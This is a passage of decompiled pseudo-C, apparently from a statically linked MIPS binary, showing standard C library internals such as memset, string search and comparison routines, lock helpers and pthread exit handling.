          if ((uVar5 != uVar7) && (puVar6[1] = puVar10[1], uVar5 - uVar7 != 1)) {
            puVar6[2] = puVar10[2];
            return pvVar3;
          }
        }
      }
    }
    else {
      if (uVar5 == 0) {
        if (((int)__dest + __n & 3) != 0) {
          bVar1 = __n == 0;
          __n = __n - 1;
          if (bVar1) {
            return pvVar3;
          }
          puVar6 = (undefined1 *)((int)__dest + __n);
          while (*puVar6 = *(undefined1 *)((int)__src + __n), ((uint)puVar6 & 3) != 0) {
            __n = __n - 1;
            puVar6 = puVar6 + -1;
            if (__n == 0xffffffff) {
              return pvVar3;
            }
          }
        }
        uVar5 = __n;
        if (3 < __n) {
          do {
            uVar5 = uVar5 - 4;
            *(undefined4 *)((int)__dest + uVar5) = *(undefined4 *)((int)__src + uVar5);
          } while (3 < uVar5);
          __n = __n & 3;
        }
      }
      if (__n == 0) {
        return pvVar3;
      }
      do {
        __n = __n - 1;
        *(undefined1 *)((int)__dest + __n) = *(undefined1 *)((int)__src + __n);
      } while (__n != 0);
    }
  }
  return pvVar3;
}

// ---- memset @ 0004f0b0 ----

void * memset(void *__s,int __c,size_t __n)

{
  undefined1 uVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  
  if (__n != 0) {
    uVar1 = (undefined1)__c;
    *(undefined1 *)__s = uVar1;
    *(undefined1 *)((int)__s + (__n - 1)) = uVar1;
    if (2 < __n) {
      *(undefined1 *)((int)__s + 1) = uVar1;
      *(undefined1 *)((int)__s + 2) = uVar1;
      *(undefined1 *)((int)__s + (__n - 2)) = uVar1;
      *(undefined1 *)((int)__s + (__n - 3)) = uVar1;
      if (6 < __n) {
        *(undefined1 *)((int)__s + 3) = uVar1;
        *(undefined1 *)((int)__s + (__n - 4)) = uVar1;
        if (8 < __n) {
          iVar2 = (__c & 0xffU) * 0x1010101;
          uVar6 = __n - (-(int)__s & 3U) & 0xfffffffc;
          piVar3 = (int *)((int)__s + (-(int)__s & 3U));
          *piVar3 = iVar2;
          *(int *)((int)piVar3 + (uVar6 - 4)) = iVar2;
          if (8 < uVar6) {
            piVar3[1] = iVar2;
            piVar3[2] = iVar2;
            *(int *)((int)piVar3 + (uVar6 - 0xc)) = iVar2;
            *(int *)((int)piVar3 + (uVar6 - 8)) = iVar2;
            if (0x18 < uVar6) {
              iVar5 = ((uint)piVar3 & 4) + 0x18;
              uVar7 = uVar6 - iVar5;
              piVar3[3] = iVar2;
              piVar3[4] = iVar2;
              piVar3[5] = iVar2;
              piVar3[6] = iVar2;
              piVar4 = (int *)((int)piVar3 + iVar5);
              *(int *)((int)piVar3 + (uVar6 - 0x1c)) = iVar2;
              *(int *)((int)piVar3 + (uVar6 - 0x18)) = iVar2;
              *(int *)((int)piVar3 + (uVar6 - 0x14)) = iVar2;
              *(int *)((int)piVar3 + (uVar6 - 0x10)) = iVar2;
              if (0x1f < uVar7) {
                piVar3 = piVar4 + ((uVar7 - 0x20 >> 5) + 1) * 8;
                do {
                  *piVar4 = iVar2;
                  piVar4[1] = iVar2;
                  piVar4[2] = iVar2;
                  piVar4[3] = iVar2;
                  piVar4[4] = iVar2;
                  piVar4[5] = iVar2;
                  piVar4[6] = iVar2;
                  piVar4[7] = iVar2;
                  piVar4 = piVar4 + 8;
                } while (piVar4 != piVar3);
              }
            }
          }
        }
      }
    }
  }
  return __s;
}

// ---- strcasecmp @ 0004f1d0 ----

int strcasecmp(char *__s1,char *__s2)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  uint __c;
  
  bVar1 = *__s1;
  do {
    __c = (uint)bVar1;
    if ((__c == 0) || ((byte)*__s2 == 0)) goto LAB_0004f260;
    if ((byte)*__s2 != __c) {
      iVar2 = tolower(__c);
      iVar3 = tolower((uint)(byte)*__s2);
      if (iVar2 != iVar3) {
        __c = (uint)(byte)*__s1;
LAB_0004f260:
        iVar2 = tolower(__c);
        iVar3 = tolower((uint)(byte)*__s2);
        return iVar2 - iVar3;
      }
    }
    bVar1 = ((byte *)__s1)[1];
    __s2 = (char *)((byte *)__s2 + 1);
    __s1 = (char *)((byte *)__s1 + 1);
  } while( true );
}

// ---- strchr @ 0004f2b0 ----

char * strchr(char *__s,int __c)

{
  byte *pbVar1;
  
  pbVar1 = (byte *)strchrnul(__s,__c);
  if ((uint)*pbVar1 != (__c & 0xffU)) {
    pbVar1 = (byte *)0x0;
  }
  return (char *)pbVar1;
}

// ---- strchrnul @ 0004f2fc ----

char * strchrnul(char *__s,int __c)

{
  byte *pbVar1;
  byte bVar2;
  size_t sVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  uVar6 = __c & 0xff;
  if (uVar6 == 0) {
    sVar3 = strlen(__s);
    return __s + sVar3;
  }
  while( true ) {
    if (((uint)__s & 3) == 0) {
      uVar4 = *(uint *)__s;
      uVar5 = uVar6 * 0x1010101 ^ uVar4;
      for (uVar4 = ~uVar4 & uVar4 + 0xfefefeff | uVar5 + 0xfefefeff & ~uVar5;
          (uVar4 & 0x80808080) == 0;
          uVar4 = uVar4 + 0xfefefeff & ~uVar4 | uVar5 + 0xfefefeff & ~uVar5) {
        uVar4 = *(uint *)((int)__s + 4);
        uVar5 = uVar4 ^ uVar6 * 0x1010101;
        __s = (char *)((int)__s + 4);
      }
      bVar2 = *__s;
      while ((bVar2 != 0 && (bVar2 != uVar6))) {
        pbVar1 = (byte *)((int)__s + 1);
        __s = (char *)((int)__s + 1);
        bVar2 = *pbVar1;
      }
      return (char *)(uint *)__s;
    }
    if (*__s == 0) break;
    if ((byte)*__s == uVar6) {
      return (char *)(uint *)__s;
    }
    __s = (char *)((int)__s + 1);
  }
  return (char *)(uint *)__s;
}

// ---- strcmp @ 0004f444 ----

int strcmp(char *__s1,char *__s2)

{
  byte bVar1;
  uint uVar2;
  
  do {
    uVar2 = (uint)*__s1;
    bVar1 = *__s2;
    if (uVar2 != (int)(char)bVar1) {
      uVar2 = (uint)(byte)*__s1;
      break;
    }
    __s1 = (char *)((byte *)__s1 + 1);
    __s2 = (char *)((byte *)__s2 + 1);
  } while (uVar2 != 0);
  return uVar2 - bVar1;
}

// ---- strcpy @ 0004f478 ----

char * strcpy(char *__dest,char *__src)

{
  stpcpy(__dest,__src);
  return __dest;
}

// ---- strcspn @ 0004f4b4 ----

size_t strcspn(char *__s,char *__reject)

{
  byte bVar1;
  char *pcVar2;
  size_t sVar3;
  uint *puVar4;
  uint uVar5;
  uint auStack_30 [8];
  
  if ((*__reject == 0) || (__reject[1] == '\0')) {
    pcVar2 = strchrnul(__s,(int)*__reject);
    sVar3 = (int)pcVar2 - (int)__s;
  }
  else {
    memset(auStack_30,0,0x20);
    bVar1 = *__reject;
    while (uVar5 = (uint)(char)bVar1, uVar5 != 0) {
      puVar4 = auStack_30 + (bVar1 >> 5);
      bVar1 = __reject[1];
      __reject = __reject + 1;
      *puVar4 = 1 << (uVar5 & 0x1f) | *puVar4;
    }
    uVar5 = (uint)*__s;
    sVar3 = 0;
    pcVar2 = __s;
    if (uVar5 != 0) {
      do {
        if ((1 << (uVar5 & 0x1f) & auStack_30[(uVar5 & 0xff) >> 5]) != 0) break;
        uVar5 = (uint)pcVar2[1];
        pcVar2 = pcVar2 + 1;
      } while (uVar5 != 0);
      return (int)pcVar2 - (int)__s;
    }
  }
  return sVar3;
}

// ---- strdup @ 0004f5e4 ----

char * strdup(char *__s)

{
  size_t sVar1;
  void *__dest;
  char *pcVar2;
  
  sVar1 = strlen(__s);
  __dest = malloc(sVar1 + 1);
  if (__dest != (void *)0x0) {
    pcVar2 = (char *)memcpy(__dest,__s,sVar1 + 1);
    return pcVar2;
  }
  return (char *)0x0;
}

// ---- strlen @ 0004f65c ----

size_t strlen(char *__s)

{
  uint *puVar1;
  char *pcVar2;
  char cVar3;
  uint uVar4;
  uint *puVar5;
  
  uVar4 = (uint)__s & 3;
  puVar5 = (uint *)__s;
  while( true ) {
    if (uVar4 == 0) {
      uVar4 = *puVar5 + 0xfefefeff & ~*puVar5;
      while ((uVar4 & 0x80808080) == 0) {
        puVar1 = puVar5 + 1;
        puVar5 = puVar5 + 1;
        uVar4 = *puVar1 + 0xfefefeff & ~*puVar1;
      }
      cVar3 = *(char *)puVar5;
      while (cVar3 != '\0') {
        pcVar2 = (char *)((int)puVar5 + 1);
        puVar5 = (uint *)((int)puVar5 + 1);
        cVar3 = *pcVar2;
      }
      return (int)puVar5 - (int)__s;
    }
    if (*(char *)puVar5 == '\0') break;
    uVar4 = (uint)((int)puVar5 + 1) & 3;
    puVar5 = (uint *)((int)puVar5 + 1);
  }
  return (int)puVar5 - (int)__s;
}

// ---- strncmp @ 0004f70c ----

int strncmp(char *__s1,char *__s2,size_t __n)

{
  uint uVar1;
  uint uVar2;
  byte *pbVar3;
  byte *pbVar4;
  
  if (__n == 0) {
    return 0;
  }
  uVar2 = (uint)(byte)*__s1;
  if (uVar2 == 0) {
    uVar1 = (uint)(byte)*__s2;
  }
  else {
    pbVar4 = (byte *)(__s1 + (__n - 1));
    while( true ) {
      pbVar3 = (byte *)__s2;
      uVar1 = (uint)*pbVar3;
      if (((uVar1 == 0) || (pbVar4 == (byte *)__s1)) ||
         (__s1 = (char *)((byte *)__s1 + 1), uVar1 != uVar2)) break;
      uVar2 = (uint)(byte)*__s1;
      __s2 = (char *)(pbVar3 + 1);
      if (uVar2 == 0) {
        return -(uint)pbVar3[1];
      }
    }
  }
  return uVar2 - uVar1;
}

// ---- strnlen @ 0004f788 ----

size_t strnlen(char *__string,size_t __maxlen)

{
  void *pvVar1;
  
  pvVar1 = memchr(__string,0,__maxlen);
  if (pvVar1 != (void *)0x0) {
    return (int)pvVar1 - (int)__string;
  }
  return __maxlen;
}

// ---- strrchr @ 0004f7f4 ----

char * strrchr(char *__s,int __c)

{
  size_t sVar1;
  char *pcVar2;
  
  sVar1 = strlen(__s);
  pcVar2 = (char *)memrchr(__s,__c,sVar1 + 1);
  return pcVar2;
}

// ---- twoway_strstr @ 0004f844 ----

void * twoway_strstr(void *param_1,byte *param_2)

{
  int iVar1;
  uint uVar2;
  void *pvVar3;
  uint uVar4;
  char *pcVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint *puVar10;
  int iVar11;
  void *pvVar12;
  uint uVar13;
  void *__s;
  uint auStack_458 [256];
  uint local_58 [9];
  int local_34;
  uint local_30;
  
  uVar7 = (uint)*param_2;
  local_58[0] = 0;
  local_58[1] = 0;
  local_58[2] = 0;
  local_58[3] = 0;
  local_58[4] = 0;
  local_58[5] = 0;
  local_58[6] = 0;
  local_58[7] = 0;
  uVar13 = 0;
  if (uVar7 != 0) {
    uVar13 = 0;
    uVar2 = uVar7;
    do {
      pcVar5 = (char *)((int)param_1 + uVar13);
      uVar4 = uVar2 >> 3 & 0x3fc;
      uVar13 = uVar13 + 1;
      uVar8 = uVar2 & 0x1f;
      puVar10 = auStack_458 + uVar2;
      if (*pcVar5 == '\0') {
        return (void *)0x0;
      }
      uVar2 = (uint)param_2[uVar13];
      *(uint *)((int)local_58 + uVar4) = 1 << uVar8 | *(uint *)((int)local_58 + uVar4);
      *puVar10 = uVar13;
    } while (uVar2 != 0);
    if (uVar13 != 1) {
      local_34 = 1;
      iVar6 = 1;
      uVar8 = 0;
      uVar4 = 0xffffffff;
      uVar2 = 1;
      uVar9 = uVar7;
      do {
        if (param_2[uVar2] == uVar9) {
          if (iVar6 == local_34) {
            uVar2 = uVar8 + iVar6;
            uVar8 = uVar4;
            goto LAB_0004f97c;
          }
          iVar6 = iVar6 + 1;
          iVar11 = iVar6 + uVar4;
          uVar9 = uVar8 + iVar6;
          uVar2 = uVar8;
        }
        else {
          if (param_2[uVar2] < uVar9) {
            local_34 = uVar2 - uVar4;
            uVar8 = uVar4;
          }
          else {
            uVar2 = uVar8 + 1;
            local_34 = 1;
          }
LAB_0004f97c:
          iVar6 = 1;
          iVar11 = uVar8 + 1;
          uVar9 = uVar2 + 1;
          uVar4 = uVar8;
        }
        uVar8 = uVar2;
        uVar2 = uVar9;
        if (uVar13 <= uVar2) goto LAB_0004f9d0;
        uVar9 = (uint)param_2[iVar11];
      } while( true );
    }
  }
  uVar7 = 0;
  uVar4 = 0xffffffff;
  local_34 = 1;
LAB_0004fa64:
  iVar6 = memcmp(param_2,param_2 + local_34,uVar7);
  if (iVar6 == 0) {
    local_30 = uVar13 - local_34;
  }
  else {
    uVar2 = (uVar13 - 1) - uVar4;
    if (uVar2 < uVar4) {
      uVar2 = uVar4;
    }
    local_34 = uVar2 + 1;
    local_30 = 0;
  }
  local_58[8] = 0;
  pvVar3 = param_1;
LAB_0004fabc:
  do {
    pvVar12 = param_1;
    __s = pvVar3;
    if ((uint)((int)pvVar3 - (int)param_1) < uVar13) goto LAB_0004fb30;
LAB_0004facc:
    param_1 = (void *)((int)pvVar12 + uVar13);
    uVar2 = (uint)*(byte *)((int)param_1 + -1);
    if ((1 << (uVar2 & 0x1f) & local_58[*(byte *)((int)param_1 + -1) >> 5]) != 0) {
      while( true ) {
        uVar8 = uVar13 - auStack_458[uVar2];
        if (uVar13 == auStack_458[uVar2]) {
          uVar2 = local_58[8];
          if (local_58[8] < uVar7) {
            uVar2 = uVar7;
          }
          goto LAB_0004fc04;
        }
        if (local_58[8] < uVar8) {
          local_58[8] = uVar8;
        }
        pvVar12 = (void *)((int)pvVar12 + local_58[8]);
        local_58[8] = 0;
        __s = pvVar3;
        if (uVar13 <= (uint)((int)pvVar3 - (int)pvVar12)) goto LAB_0004facc;
LAB_0004fb30:
        pvVar3 = memchr(__s,0,uVar13 | 0x3f);
        if (pvVar3 == (void *)0x0) break;
        if ((uint)((int)pvVar3 - (int)pvVar12) < uVar13) {
          return (void *)0x0;
        }
        param_1 = (void *)((int)pvVar12 + uVar13);
        uVar2 = (uint)*(byte *)((int)param_1 + -1);
        if ((1 << (uVar2 & 0x1f) & local_58[*(byte *)((int)param_1 + -1) >> 5]) == 0)
        goto LAB_0004fb90;
      }
      pvVar3 = (void *)((int)__s + (uVar13 | 0x3f));
      goto LAB_0004facc;
    }
LAB_0004fb90:
    local_58[8] = 0;
  } while( true );
LAB_0004f9d0:
  iVar11 = 1;
  iVar6 = 1;
  uVar8 = 0;
  uVar9 = 0xffffffff;
  uVar2 = 1;
  do {
    if (param_2[uVar2] == uVar7) {
      if (iVar6 == iVar11) {
        uVar2 = uVar8 + iVar6;
        uVar8 = uVar9;
        goto LAB_0004f9f8;
      }
      iVar6 = iVar6 + 1;
      iVar1 = uVar9 + iVar6;
      uVar7 = iVar6 + uVar8;
      uVar2 = uVar8;
    }
    else {
      if (uVar7 < param_2[uVar2]) {
        iVar11 = uVar2 - uVar9;
        uVar8 = uVar9;
      }
      else {
        uVar2 = uVar8 + 1;
        iVar11 = 1;
      }
LAB_0004f9f8:
      iVar6 = 1;
      iVar1 = uVar8 + 1;
      uVar7 = uVar2 + 1;
      uVar9 = uVar8;
    }
    uVar8 = uVar2;
    uVar2 = uVar7;
    if (uVar13 <= uVar2) break;
    uVar7 = (uint)param_2[iVar1];
  } while( true );
  uVar7 = uVar4 + 1;
  if (uVar4 + 1 < uVar9 + 1) {
    uVar7 = uVar9 + 1;
    uVar4 = uVar9;
    local_34 = iVar11;
  }
  goto LAB_0004fa64;
LAB_0004fc04:
  uVar8 = uVar7;
  if (param_2[uVar2] == 0) goto LAB_0004fc20;
  if (*(byte *)((int)pvVar12 + uVar2) != param_2[uVar2]) {
    param_1 = (void *)((int)pvVar12 + (uVar2 - uVar4));
    local_58[8] = 0;
    goto LAB_0004fabc;
  }
  uVar2 = uVar2 + 1;
  goto LAB_0004fc04;
LAB_0004fc20:
  do {
    uVar2 = uVar8 - 1;
    if (uVar8 <= local_58[8]) {
      return pvVar12;
    }
    uVar8 = uVar2;
  } while (param_2[uVar2] == *(byte *)((int)pvVar12 + uVar2));
  param_1 = (void *)((int)pvVar12 + local_34);
  local_58[8] = local_30;
  goto LAB_0004fabc;
}

// ---- strstr @ 0004fc94 ----

char * strstr(char *__haystack,char *__needle)

{
  ushort *puVar1;
  byte *pbVar2;
  uint *puVar3;
  char *pcVar4;
  uint uVar5;
  
  if (*__needle == 0) {
    return __haystack;
  }
  puVar3 = (uint *)strchr(__haystack,(int)*__needle);
  if (puVar3 == (uint *)0x0) {
    return (char *)0x0;
  }
  if (__needle[1] == 0) {
    return (char *)puVar3;
  }
  if (*(byte *)((int)puVar3 + 1) != 0) {
    if (__needle[2] == 0) {
      uVar5 = (uint)*(ushort *)puVar3;
      do {
        if (uVar5 == *(ushort *)__needle) {
          return (char *)puVar3;
        }
        puVar1 = (ushort *)((int)puVar3 + 2);
        uVar5 = (uVar5 & 0xff) << 8 | (uint)*(byte *)puVar1;
        puVar3 = (uint *)((int)puVar3 + 1);
      } while (*(byte *)puVar1 != 0);
    }
    else if (*(byte *)((int)puVar3 + 2) != 0) {
      if (__needle[3] == '\0') {
        uVar5 = (uint)*(byte *)((int)puVar3 + 1) << 0x10 | (uint)*(byte *)((int)puVar3 + 2) << 8 |
                (uint)*(byte *)puVar3 << 0x18;
        puVar1 = (ushort *)((int)puVar3 + 2);
        while (((uint)(byte)__needle[1] << 0x10 | (uint)(byte)__needle[2] << 8 |
               (uint)(byte)*__needle << 0x18) != uVar5) {
          uVar5 = ((byte)*puVar1 | uVar5) << 8;
          if ((byte)*puVar1 == 0) {
            return (char *)0x0;
          }
          puVar3 = (uint *)((int)puVar1 + -1);
          puVar1 = (ushort *)((int)puVar1 + 1);
        }
      }
      else {
        if ((byte)*puVar3 == 0) {
          return (char *)0x0;
        }
        if (__needle[4] != '\0') {
          pcVar4 = (char *)twoway_strstr(puVar3,__needle);
          return pcVar4;
        }
        uVar5 = *puVar3;
        pbVar2 = (byte *)((int)puVar3 + 3);
        while (*(uint *)__needle != uVar5) {
          uVar5 = (uint)pbVar2[1] | uVar5 << 8;
          if (pbVar2[1] == 0) {
            return (char *)0x0;
          }
          puVar3 = (uint *)(pbVar2 + -2);
          pbVar2 = pbVar2 + 1;
        }
      }
      return (char *)puVar3;
    }
  }
  return (char *)0x0;
}

// ---- strtok_r @ 0004fea0 ----

char * strtok_r(char *__s,char *__delim,char **__save_ptr)

{
  size_t sVar1;
  char *pcVar2;
  char *__s_00;
  
  if ((__s == (char *)0x0) && (__s = *__save_ptr, __s == (char *)0x0)) {
    __s_00 = (char *)0x0;
  }
  else {
    sVar1 = strspn(__s,__delim);
    __s_00 = __s + sVar1;
    if (*__s_00 == '\0') {
      *__save_ptr = (char *)0x0;
      return (char *)0x0;
    }
    sVar1 = strcspn(__s_00,__delim);
    pcVar2 = __s_00 + sVar1;
    if (*pcVar2 != '\0') {
      *pcVar2 = '\0';
      *__save_ptr = pcVar2 + 1;
      return __s_00;
    }
    *__save_ptr = (char *)0x0;
  }
  return __s_00;
}

// ---- a_cas @ 0004ff8c ----

void a_cas(int *param_1,int param_2,int param_3)

{
  SYNC(0);
  if (param_2 == *param_1) {
    *param_1 = param_3;
  }
  SYNC(0);
  return;
}

// ---- a_fetch_add @ 0004ffb8 ----

void a_fetch_add(int *param_1,int param_2)

{
  SYNC(0);
  *param_1 = *param_1 + param_2;
  SYNC(0);
  return;
}

// ---- __lock @ 0004ffe0 ----
void __lock(undefined4 param_1)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined *puVar5;
  int iVar6;
  int iVar7;
  
  iVar4 = (int)(char)PTR___libc_00090698[3];
  if (iVar4 != 0) {
    puVar5 = PTR___libc_00090698;
    iVar2 = a_cas(param_1,0,0x80000001);
    if (iVar4 < 0) {
      puVar5[3] = 0;
    }
    if (iVar2 != 0) {
      iVar4 = 10;
      iVar7 = 0x7fffffff;
      iVar6 = -0x7fffffff;
      do {
        iVar3 = iVar2;
        if (iVar2 < 0) {
          iVar3 = iVar2 + iVar7;
        }
        iVar2 = a_cas(param_1,iVar3,iVar3 + iVar6);
        iVar4 = iVar4 + -1;
        if (iVar3 == iVar2) {
          return;
        }
      } while (iVar4 != 0);
      iVar4 = a_fetch_add();
      iVar4 = iVar4 + 1;
      do {
        if (iVar4 < 0) {
          syscall(0);
          iVar4 = iVar4 + 0x7fffffff;
        }
        iVar2 = a_cas(param_1,iVar4,iVar4 + -0x80000000);
        bVar1 = iVar4 != iVar2;
        iVar4 = iVar2;
      } while (bVar1);
    }
  }
  return;
}

// ---- __unlock @ 00050148 ----

int __unlock(int *param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  int iVar1;
  int iVar2;
  
  if (*param_1 < 0) {
    iVar1 = a_fetch_add(param_1,0x7fffffff);
    if (iVar1 != -0x7fffffff) {
      iVar1 = 0x108e;
      syscall(0);
      iVar2 = 0x108e;
      if (param_4 != 0) {
        iVar2 = -0x108e;
      }
      if (iVar2 == -0x59) {
        iVar1 = 0x108e;
        syscall(0);
      }
    }
    return iVar1;
  }
  return *param_1;
}

// ---- sccp @ 000501ec ----

int sccp(int param_1)

{
  int in_stack_00000010;
  
  syscall(0);
  if ((in_stack_00000010 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- __syscall_cp @ 00050244 ----

void __syscall_cp(void)

{
  sccp();
  return;
}

// ---- __inhibit_ptc @ 00050260 ----

void __inhibit_ptc(void)

{
  pthread_rwlock_wrlock((pthread_rwlock_t *)(PTR_DAT_00090148 + -0x2f4c));
  return;
}

// ---- __acquire_ptc @ 00050280 ----

void __acquire_ptc(void)

{
  pthread_rwlock_rdlock((pthread_rwlock_t *)(PTR_DAT_00090148 + -0x2f4c));
  return;
}

// ---- __release_ptc @ 000502a0 ----

void __release_ptc(void)

{
  pthread_rwlock_unlock((pthread_rwlock_t *)(PTR_DAT_00090148 + -0x2f4c));
  return;
}

// ---- pthread_attr_destroy @ 000502c0 ----

int pthread_attr_destroy(pthread_attr_t *__attr)

{
  return 0;
}

// ---- pthread_attr_init @ 000502c8 ----

int pthread_attr_init(pthread_attr_t *__attr)

{
  memset(__attr,0,0x24);
  __acquire_ptc();
  __attr->__align = *(long *)PTR___default_stacksize_0009089c;
  *(undefined4 *)(__attr->__size + 4) = *(undefined4 *)PTR___default_guardsize_000908a0;
  __release_ptc();
  return 0;
}

// ---- pthread_attr_setstacksize @ 00050354 ----

int pthread_attr_setstacksize(pthread_attr_t *__attr,size_t __stacksize)

{
  int iVar1;
  
  iVar1 = 0x16;
  if (__stacksize - 0x800 < 0x40000000) {
    *(char *)((int)__attr + 8) = '\0';
    *(char *)((int)__attr + 9) = '\0';
    *(char *)((int)__attr + 10) = '\0';
    *(char *)((int)__attr + 0xb) = '\0';
    __attr->__align = __stacksize;
    iVar1 = 0;
  }
  return iVar1;
}

// ---- _pthread_cleanup_push @ 0005037c ----

void _pthread_cleanup_push(undefined4 *param_1,undefined4 param_2,undefined4 param_3)

{
  *param_1 = param_2;
  param_1[1] = param_3;
  __do_cleanup_push();
  return;
}

// ---- _pthread_cleanup_pop @ 00050398 ----

void _pthread_cleanup_pop(undefined4 *param_1,int param_2)

{
  __do_cleanup_pop();
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
    return;
  }
  return;
}

// ---- __syscall3 @ 00050404 ----

int __syscall3(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  syscall(0);
  if ((param_4 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- a_cas @ 00050444 ----

void a_cas(int *param_1,int param_2,int param_3)

{
  SYNC(0);
  if (param_2 == *param_1) {
    *param_1 = param_3;
  }
  SYNC(0);
  return;
}

// ---- init_file_lock @ 00050470 ----

void init_file_lock(int param_1)

{
  if ((param_1 != 0) && (*(int *)(param_1 + 0x4c) < 0)) {
    *(undefined4 *)(param_1 + 0x4c) = 0;
  }
  return;
}

// ---- __wake.constprop.0 @ 00050494 ----

void __wake_constprop_0(undefined4 param_1,int param_2)

{
  int iVar1;
  
  iVar1 = __syscall3(0x108e,param_1,(uint)(param_2 != 0) << 7 | 1,1);
  if (iVar1 == -0x59) {
    __syscall3(0x108e,param_1,1,1);
    return;
  }
  return;
}

// ---- __syscall1.isra.0 @ 00050528 ----

undefined4 __syscall1_isra_0(undefined4 param_1)

{
  syscall(0);
  return param_1;
}

// ---- a_swap @ 00050540 ----

undefined4 a_swap(undefined4 *param_1,undefined4 param_2)

{
  undefined4 uVar1;
  
  SYNC(0);
  uVar1 = *param_1;
  *param_1 = param_2;
  SYNC(0);
  return uVar1;
}

// ---- dummy_0 @ 00050564 ----

void dummy_0(void)

{
  return;
}

// ---- __tl_lock @ 0005056c ----

void __tl_lock(void)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  undefined4 in_HW_ULR;
  
  puVar1 = PTR___thread_list_lock_000908ac;
  iVar3 = getHWRegister(in_HW_ULR);
  iVar3 = *(int *)(iVar3 + -0x7060);
  if (iVar3 == *(int *)PTR___thread_list_lock_000908ac) {
    *(int *)(PTR_DAT_00090148 + -0x2f1c) = *(int *)(PTR_DAT_00090148 + -0x2f1c) + 1;
  }
  else {
    while (iVar2 = a_cas(puVar1,0,iVar3), iVar2 != 0) {
      __wait();
    }
  }
  return;
}

// ---- __tl_unlock @ 0005062c ----

void __tl_unlock(void)

{
  undefined *puVar1;
  
  puVar1 = PTR___thread_list_lock_000908ac;
  if (*(int *)(PTR_DAT_00090148 + -0x2f1c) != 0) {
    *(int *)(PTR_DAT_00090148 + -0x2f1c) = *(int *)(PTR_DAT_00090148 + -0x2f1c) + -1;
    return;
  }
  SYNC(0);
  *(undefined4 *)PTR___thread_list_lock_000908ac = 0;
  SYNC(0);
  if (*(int *)(PTR_DAT_00090148 + -0x2f20) != 0) {
    __wake_constprop_0(puVar1,0);
    return;
  }
  return;
}

// ---- __tl_sync @ 000506a0 ----

void __tl_sync(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar2 = PTR___thread_list_lock_000908ac;
  puVar1 = PTR_DAT_00090148;
  SYNC(0);
  if (*(int *)PTR___thread_list_lock_000908ac != 0) {
    __wait(PTR___thread_list_lock_000908ac,PTR_DAT_00090148 + -0x2f20,
           *(int *)PTR___thread_list_lock_000908ac,0);
    if (*(int *)(puVar1 + -0x2f20) != 0) {
      __wake_constprop_0(puVar2,0);
      return;
    }
  }
  return;
}

// ---- pthread_exit @ 00050728 ----

void pthread_exit(void *__retval)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  code *pcVar10;
  undefined4 in_HW_ULR;
  undefined1 auStack_a8 [132];
  
  iVar5 = getHWRegister(in_HW_ULR);
  iVar8 = iVar5 + -0x7070;
  *(undefined1 *)(iVar5 + -0x7050) = 1;
  *(void **)(iVar5 + -0x7038) = __retval;
  *(undefined1 *)(iVar5 + -0x704f) = 0;
  while (puVar2 = *(undefined4 **)(iVar5 + -0x7034), puVar2 != (undefined4 *)0x0) {
    pcVar10 = (code *)*puVar2;
    uVar6 = puVar2[1];
    *(undefined4 *)(iVar5 + -0x7034) = puVar2[2];
    (*pcVar10)(uVar6);
  }
  dummy_0();
  __block_app_sigs(auStack_a8);
  iVar3 = a_cas(iVar5 + -0x7058,2,1);
  if ((iVar3 == 3) && (*(int *)(iVar5 + -0x704c) != 0)) {
    __vm_wait();
  }
  iVar9 = iVar5 + -0x7014;
  __lock(iVar9);
  __tl_lock();
  if (*(int *)(iVar5 + -0x7068) == iVar8) {
    __tl_unlock();
    __unlock(iVar9);
    *(int *)(iVar5 + -0x7058) = iVar3;
    __restore_sigs(auStack_a8);
    (*(code *)PTR_exit_000906cc)(0);
    return;
  }
  __vm_lock();
  while ((puVar2 = *(undefined4 **)(iVar5 + -0x702c), puVar2 != (undefined4 *)0x0 &&
         (puVar2 != (undefined4 *)(iVar5 + -0x702c)))) {
    iVar7 = puVar2[-2];
    uVar6 = puVar2[-4];
    *(undefined4 **)(iVar5 + -0x7024) = puVar2;
    *(undefined4 *)(iVar5 + -0x702c) = *puVar2;
    iVar4 = a_swap(puVar2 + -3,0x40000000,uVar6);
    *(undefined4 *)(iVar5 + -0x7024) = 0;
    if ((iVar4 < 0) || (iVar7 != 0)) {
      __wake_constprop_0();
    }
  }
  __vm_unlock();
  dummy_0();
  dummy_0();
  puVar1 = PTR___libc_00090698;
  iVar4 = *(int *)(PTR___libc_00090698 + 4);
  *(int *)(PTR___libc_00090698 + 4) = iVar4 + -1;
  if (iVar4 + -1 == 0) {
    puVar1[3] = 0xff;
  }
  iVar4 = *(int *)(iVar5 + -0x7068);
  *(undefined4 *)(iVar4 + 4) = *(undefined4 *)(iVar5 + -0x706c);
  *(int *)(*(int *)(iVar5 + -0x706c) + 8) = iVar4;
  *(int *)(iVar5 + -0x7068) = iVar8;
  *(int *)(iVar5 + -0x706c) = iVar8;
  if ((iVar3 == 3) && (*(int *)(iVar5 + -0x704c) != 0)) {
    __block_all_sigs(auStack_a8);
    if (*(int *)(iVar5 + -0x7028) != 0) {
      syscall(0);
    }
    __unmapself(*(undefined4 *)(iVar5 + -0x704c),*(undefined4 *)(iVar5 + -0x7048));
  }
  SYNC(0);
  *(undefined4 *)(iVar5 + -0x7058) = 0;
  SYNC(0);
  __wake_constprop_0(iVar5 + -0x7058,1);
  *(undefined4 *)(iVar5 + -0x7060) = 0;
  __unlock(iVar9);
  do {
    __syscall1_isra_0(0xfa1,0);
  } while( true );
}

// ---- start @ 00050aa0 ----

void start(undefined4 *param_1)

{
  int iVar1;
  void *__retval;
  undefined4 uVar2;
  undefined4 *puVar3;
  
  if (param_1[2] != 0) {
    puVar3 = param_1 + 2;
    iVar1 = a_cas(puVar3,1,2);
    if (iVar1 == 1) {
      __wait();
    }
